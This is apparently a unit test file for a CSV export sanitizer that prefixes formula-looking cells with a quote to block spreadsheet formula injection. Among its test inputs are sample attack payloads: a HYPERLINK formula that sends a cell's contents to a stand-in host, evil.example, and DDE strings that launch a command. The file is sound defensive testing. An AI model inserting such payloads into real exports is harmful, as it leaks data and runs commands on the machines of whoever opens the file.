/**
 * CSV exports never hand a text cell to a spreadsheet as a formula (CWE-1236): registry/export/columns.ts
 * neutralizeFormula(). Exports carry text typed by anyone — the website's inquiries «طلبات الالتحاق», the marketing
 * site's leads — so `=`, `@`, a tab, a CR, and a `+` / `-` that is not a plain number get a leading `'`; numbers as
 * people write them (phones, amounts) are left alone.
 */
import { describe, expect, it } from 'vitest';
import { neutralizeFormula } from '../../src/registry/export/columns.js';

describe('neutralizeFormula', () => {
  it('turns every formula-looking text into plain text', () => {
    for (const s of [
      '=HYPERLINK("https://evil.example/?d="&A2,"x")', '=1+1', '@SUM(1+1)', "+cmd|' /C calc'!A0", "-2+cmd|' /C calc'!A0", '-2+3', '+A1',
      '\t=1+1', '\r=1+1', '-', '+', '=',
    ]) expect(neutralizeFormula(s), s).toBe(`'${s}`);
  });

  it('leaves plain text and plain numbers as they are', () => {
    for (const s of ['', 'يوسف أحمد', 'Ahmed', '+201012345678', '+20 10 1234 5678', '-150.50', '-1,250', '01012345678', '(02) 2345 6789', 'a=b', 'x@y.z']) {
      expect(neutralizeFormula(s), s).toBe(s);
    }
  });
});
